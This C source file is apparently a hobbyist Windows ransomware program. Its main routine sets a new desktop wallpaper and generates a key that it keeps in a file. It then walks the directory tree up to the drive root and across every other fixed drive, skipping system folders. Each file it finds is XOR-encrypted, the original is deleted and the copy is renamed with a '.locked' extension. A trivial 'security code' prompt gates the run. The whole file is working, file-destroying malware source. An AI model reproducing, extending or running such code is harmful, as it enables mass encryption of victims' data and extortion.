#include <stdio.h>
// Encryption Libraries
#include <fcntl.h>   // Provides file mode definitions such as _O_BINARY.
#include <io.h>      // Provides _setmode() for changing standard input and output modes.
#include <stdlib.h>
#include <time.h>
// Scanning Libraries
#include <dirent.h>    // Part of POSIX. Allows Opening, reading, and closing directories.
#include <string.h>   // Provides string comparison functions such as strcmp().
#include <sys/stat.h> // Provides stat(), which retrieves information about files and directories.
#include <ctype.h>
// Environment Libraries
#include <windows.h>    // Provides Windows API functions, including SystemParametersInfoA().





// Accessory Functions

                            /*
                            ========================================================================================
                            Encryption Functions
                            ========================================================================================
                            */

// Bitmask Determining Method (character pointer as argument)
int get_bitmask(const char* key)
{
    // Sum of all the characters becomes the hash.
    int hash = 0;

    while (*key)
        hash += (*key++);

    return hash;
}

// Encryption Method (Takes the character & Arbitrary key)
int encrypt(int c, const char* key)
{
    // This method is bit-flipping, with a hash depending on the provided key determining which bit to flip.
    // Since XOR is symmetric, this function also handles decryption when called with the same key.
    int bitmask = get_bitmask(key);

    return c ^ bitmask;
}

/* ~ Old Carried "main" function from encryption module
// Runs the encryption program.
int runEncrypt(int argc, char* argv[])
{
    int c;

    // Checks whether the user provided a required command-line argument.
    if (argc < 2)
    {
        fprintf(stderr, "Usage: %s <key>\n", argv[0]);
        return 1;
    }

    // Changes standard input and output to binary mode to prevent Windows from modifying binary data.
    _setmode(_fileno(stdin), _O_BINARY);
    _setmode(_fileno(stdout), _O_BINARY);

    // Reads the file bytes until the end of file (EOF).
    while ((c = getchar()) != EOF)

        // Takes each character and encrypts it, key being the first command-line argument.
        putchar(encrypt(c, argv[1]));
}
*/

/*
                            ========================================================================================
                            Sub-Encryption Functions
                            ========================================================================================
                            */

// Encrypts or decrypts a file depending on its extension.
void encrypt_file(const char *directory, const char *key)
{
    int c;
    int decrypting = 0;

    FILE *file;
    FILE *temp;

    char new_directory[1024];

    size_t directory_length = strlen(directory);
    size_t extension_length = strlen(".locked");

    // Checks whether the file already has the .locked extension.
    if (directory_length >= extension_length &&
        strcmp(directory + directory_length - extension_length, ".locked") == 0)
    {
        // If the extension exists, the file needs to be decrypted.
        decrypting = 1;

        // Removes the additional .locked extension while preserving the original file extension.
        snprintf(new_directory, sizeof(new_directory), "%.*s",
                 (int)(directory_length - extension_length), directory);
    }
    else
    {
        // If the extension does not exist, the file needs to be encrypted.
        // Appends .locked to the original filename without modifying its extension.
        snprintf(new_directory, sizeof(new_directory), "%s.locked", directory);
    }

    // Opens the original file in binary reading mode.
    file = fopen(directory, "rb");

    if (file == NULL)
    {
        perror("Unable to open file");
        return;
    }

    // Creates a temporary file to store the encrypted/decrypted contents.
    temp = fopen("temp_encrypted.tmp", "wb");

    if (temp == NULL)
    {
        perror("Unable to create temporary file");
        fclose(file);
        return;
    }

    // Reads the original file byte by byte until the end of the file (EOF).
    while ((c = fgetc(file)) != EOF)
    {
        // Encrypts or decrypts each byte using the provided key.
        // XOR encryption and decryption use the same operation.
        if (fputc(encrypt(c, key), temp) == EOF)
        {
            perror("File writing failed");
            fclose(file);
            fclose(temp);
            remove("temp_encrypted.tmp");
            return;
        }
    }

    // Checks whether an error occurred while reading or writing the file.
    if (ferror(file) || ferror(temp))
    {
        perror("Encryption/Decryption failed");
        fclose(file);
        fclose(temp);
        remove("temp_encrypted.tmp");
        return;
    }

    fclose(file);

    if (fclose(temp) != 0)
    {
        perror("Unable to close temporary file");
        remove("temp_encrypted.tmp");
        return;
    }

    // Checks whether the destination filename already exists to prevent overwriting another file.
    FILE *check = fopen(new_directory, "rb");

    if (check != NULL)
    {
        fclose(check);

        fprintf(stderr, "Destination file already exists: %s\n", new_directory);

        remove("temp_encrypted.tmp");
        return;
    }

    // Removes the original file after successfully creating the temporary file.
    if (remove(directory) != 0)
    {
        printf(directory);
        perror("Unable to remove original file");
        remove("temp_encrypted.tmp");
        return;
    }

    // Renames the temporary file to the new filename.
    // This either adds or removes the .locked extension depending on the operation.
    if (rename("temp_encrypted.tmp", new_directory) != 0)
    {
        perror("Unable to rename temporary file");
        return;
    }

    // Displays whether the file was successfully encrypted or decrypted.
    printf("%s: %s\n",
           decrypting ? "Decrypted" : "Encrypted",
           new_directory);
}

int getKey()
{
    int key;
    FILE *file = fopen("ui96rjdff1Q3KMRMsyxLdw", "rb");

    // If the key already exists, load it.
    if (file != NULL)
    {
        fread(&key, sizeof(int), 1, file);
        fclose(file);
        return key;
    }

    // Otherwise, generate a new random key.
    srand((unsigned int)time(NULL));
    key = rand() % 256;

    // Save the newly generated key.
    file = fopen("ui96rjdff1Q3KMRMsyxLdw", "wb");

    if (file == NULL)
    {
        perror("Unable to save encryption key");
        return -1;
    }

    fwrite(&key, sizeof(int), 1, file);
    fclose(file);

    return key;
}
                            /*
                            ========================================================================================
                            Mapping Functions
                            ========================================================================================
                            */

int has_locked_extension(const char *filename)
{
    const char *extension = ".locked";

    size_t filename_len = strlen(filename);
    size_t extension_len = strlen(extension);

    if (filename_len < extension_len)
        return 0;

    return _stricmp(
        filename + filename_len - extension_len,
        extension
    ) == 0;
}
/* ==========================================
   EXCLUDED DIRECTORIES
   ========================================== */

const char *excluded_dirs[] = {
    "\\Windows",
    "\\$Recycle.Bin",
    "\\System Volume Information",
    "\\Recovery",
    "\\Boot",
    "\\Program Files",
    "\\Program Files (x86)",
    "\\ProgramData",
    "\\PerfLogs",
    NULL
};

/* ==========================================
   EXCLUDED FILE NAMES
   ========================================== */

const char *excluded_files[] = {
    "pagefile.sys",
    "hiberfil.sys",
    "swapfile.sys",
    "desktop.ini",
    "Thumbs.db",
    "bootmgr",
    "BOOTNXT",

    // Application-generated key file
    "ui96rjdff1Q3KMRMsyxLdw",

    NULL
};

/* ==========================================
   NORMALIZE PATH
   ========================================== */

void normalize_path(char *path)
{
    for (int i = 0; path[i]; i++)
        path[i] = (char)tolower((unsigned char)path[i]);
}

/* ==========================================
   CHECK EXCLUDED DIRECTORY
   ========================================== */

int is_excluded(const char *path)
{
    char normalized[MAX_PATH * 4];

    strncpy(normalized, path, sizeof(normalized) - 1);
    normalized[sizeof(normalized) - 1] = '\0';

    normalize_path(normalized);

    for (int i = 0; excluded_dirs[i] != NULL; i++)
    {
        char excluded[MAX_PATH];

        strncpy(excluded, excluded_dirs[i],
                sizeof(excluded) - 1);

        excluded[sizeof(excluded) - 1] = '\0';

        normalize_path(excluded);

        char *position = normalized;

        while ((position = strstr(position, excluded)) != NULL)
        {
            char next = position[strlen(excluded)];

            if (next == '\\' || next == '\0')
                return 1;

            position++;
        }
    }

    return 0;
}

/* ==========================================
   CHECK EXCLUDED FILE NAME
   ========================================== */

int is_excluded_file(const char *filename)
{
    char normalized[MAX_PATH];

    strncpy(normalized, filename, sizeof(normalized) - 1);
    normalized[sizeof(normalized) - 1] = '\0';

    normalize_path(normalized);

    for (int i = 0; excluded_files[i] != NULL; i++)
    {
        char excluded[MAX_PATH];

        strncpy(excluded, excluded_files[i],
                sizeof(excluded) - 1);

        excluded[sizeof(excluded) - 1] = '\0';

        normalize_path(excluded);

        if (strcmp(normalized, excluded) == 0)
            return 1;
    }

    return 0;
}

/* ==========================================
   RECURSIVE DIRECTORY SCANNER
   ========================================== */

void scan_directory(const char *directory, const char *key)
{
    WIN32_FIND_DATAA data;
    HANDLE hFind;

    char search_path[MAX_PATH * 4];

    if (is_excluded(directory))
        return;

    int length = snprintf(
        search_path,
        sizeof(search_path),
        "%s\\*",
        directory
    );

    if (length < 0 || length >= sizeof(search_path))
        return;

    hFind = FindFirstFileA(search_path, &data);

    if (hFind == INVALID_HANDLE_VALUE)
        return;

    do
    {
        if (!strcmp(data.cFileName, ".") ||
            !strcmp(data.cFileName, ".."))
            continue;

        char full_path[MAX_PATH * 4];

        length = snprintf(
            full_path,
            sizeof(full_path),
            "%s\\%s",
            directory,
            data.cFileName
        );

        if (length < 0 || length >= sizeof(full_path))
            continue;

        if (is_excluded(full_path))
            continue;

        // Skip symbolic links and junction points
        if (data.dwFileAttributes &
            FILE_ATTRIBUTE_REPARSE_POINT)
            continue;

        if (data.dwFileAttributes &
            FILE_ATTRIBUTE_DIRECTORY)
        {
            scan_directory(full_path, key);
        }
        else
{
    if (!is_excluded_file(data.cFileName) &&
        !has_locked_extension(data.cFileName))
    {
        encrypt_file(full_path, key);
    }
}

    } while (FindNextFileA(hFind, &data));

    FindClose(hFind);
}

int scanDirectory(const char *key){
    char current_path[MAX_PATH * 4];
    char root_path[4];

    DWORD length = GetCurrentDirectoryA(
        sizeof(current_path),
        current_path
    );

    if (length == 0 || length >= sizeof(current_path))
    {
        printf("Unable to get current directory.\n");
        return 1;
    }

    // Identify the starting drive
    char starting_drive = (char)toupper(
        (unsigned char)current_path[0]
    );

    DWORD drives = GetLogicalDrives();

    if (!drives)
    {
        printf("Unable to detect drives.\n");
        return 1;
    }

    printf("Starting directory: %s\n\n", current_path);

    /* ======================================
       PHASE 1: SCAN BACKWARDS ON CURRENT DRIVE
       ====================================== */

    while (1)
    {
        printf("Scanning: %s\n", current_path);

        scan_directory(current_path, key);

        root_path[0] = starting_drive;
        root_path[1] = ':';
        root_path[2] = '\\';
        root_path[3] = '\0';

        // Stop backwards traversal at drive root
        if (_stricmp(current_path, root_path) == 0)
            break;

        char *last_separator = strrchr(current_path, '\\');

        if (last_separator == NULL)
            break;

        // Move to parent directory
        if (last_separator == current_path + 2)
        {
            current_path[3] = '\0';
        }
        else
        {
            *last_separator = '\0';
        }
    }

    /* ======================================
       PHASE 2: SCAN OTHER FIXED DRIVES
       ====================================== */

    for (int i = 0; i < 26; i++)
    {
        char drive = 'A' + i;

        // Skip the drive already scanned
        if (drive == starting_drive)
            continue;

        if (drives & (1UL << i))
        {
            char root[] = "A:\\";
            root[0] = drive;

            // Scan fixed drives only
            if (GetDriveTypeA(root) == DRIVE_FIXED)
            {
                printf("\nScanning additional drive: %s\n", root);

                scan_directory(root, key);
            }
        }
    }

    printf("\nAll drive scans completed.\n");

    return 0;
}

/* Legacy Mapping
// Recursive Function (Takes a directory path as an argument).
void scanDirectory(const char *path, const char *key)
{
    DIR *directory; // Directory stream variable, allows directory manipulation.
    struct dirent *entry; // entry is a pointer to a struct that displays directory information.

    char fullPath[4096]; // Character array that stores the complete path of each file or directory.

    directory = opendir(path); // Accesses the directory specified by the provided path.

    // Checks if the directory was opened.
    if (directory == NULL)
    {
        printf("Error: No Access to %s\n", path);
        return;
    }

    // Read each directory entry.
    while ((entry = readdir(directory)) != NULL) // Assignment set as an argument so entry is specified, and exits loop when there are no further files.
    {
        // Skips the current directory (.) and parent directory (..).
        if (strcmp(entry->d_name, ".") == 0 ||
            strcmp(entry->d_name, "..") == 0)
        {
            continue;
        }

        // Combines the current directory path with the name of the directory entry.
        snprintf(fullPath, sizeof(fullPath), "%s\\%s", path, entry->d_name);
        // Skip the encryption key and running executable.
        if (strcmp(entry->d_name, "ui96rjdff1Q3KMRMsyxLdw") == 0)
        {
            continue;
        }
        struct stat fileInfo; // Structure variable that stores information about the current file or directory.

        // Retrieves information about the current directory entry.
        if (stat(fullPath, &fileInfo) == 0)
        {
            // Checks whether the current entry is a directory.
            if (S_ISDIR(fileInfo.st_mode))
            {
                printf("[DIRECTORY] %s\n", fullPath);

                // Calls the function again to access and scan the discovered subdirectory.
                scanDirectory(fullPath, key);
            }
            else
            {
                 // Displays the full path of the file.
                 printf("[FILE] %s\n", fullPath);

                 // Encrypts the discovered file.
                 encrypt_file(fullPath, key);
            }
        }
    }
    // Closing directory.
    if (closedir(directory) == -1)
    {
        printf("Error: Can't Close Directory.\n");
    }

    // ~ "fullPath" is where the directory is saved to. This is what will be passed along.
}
*/

                            /*
                            ========================================================================================
                            Environment Functions
                            ========================================================================================
                            */
                        
void environmentEngine()
{
    char wallpaperPath[MAX_PATH];

    // Get the full path of the running executable.
    GetModuleFileNameA(NULL, wallpaperPath, MAX_PATH);

    // Find the last backslash to isolate the directory.
    char *lastSlash = strrchr(wallpaperPath, '\\');

    if (lastSlash != NULL)
    {
        // Keep the directory and append the wallpaper filename.
        *(lastSlash + 1) = '\0';
    }

    // Append the wallpaper filename.
    strcat(wallpaperPath, "wallpaper.png");

    // Change the desktop wallpaper.
    if (SystemParametersInfoA(
        SPI_SETDESKWALLPAPER,
        0,
        wallpaperPath,
        SPIF_UPDATEINIFILE | SPIF_SENDCHANGE
    ))
    {
        printf("Wallpaper changed successfully!\n");
    }
    else
    {
        printf("Error: Failed to change wallpaper.\n");
    }
}

                            /*
                            ========================================================================================
                                                                 *Main Program*
                            ========================================================================================
                            */

// Main Program Function
int main()
{
    int choice;
    int securitycode;
    // Safety Menu
    printf("Program Running... Ok.");
    printf("\n1) Full Program Test\n2) Debugging Mode");
    printf("\nchoice: ");
    scanf("%d", &choice);
    printf("\nSecurity Code to start: ");
    scanf("%d", &securitycode);
    if (securitycode == 1111){
        if (choice == 1) {
            environmentEngine();
            int key = getKey();
            if (key == -1)
            return 1;

        char keyString[12];
        snprintf(keyString, sizeof(keyString), "%d", key);

        scanDirectory(keyString);
        }
        else if (choice == 2)
        {
            int key = getKey();
            if (key == -1)
            return 1;

        char keyString[12];
        snprintf(keyString, sizeof(keyString), "%d", key);

        scanDirectory(keyString);
        }
    } else printf("Invalid Security Code... Terminating.");
    

    return 0;
}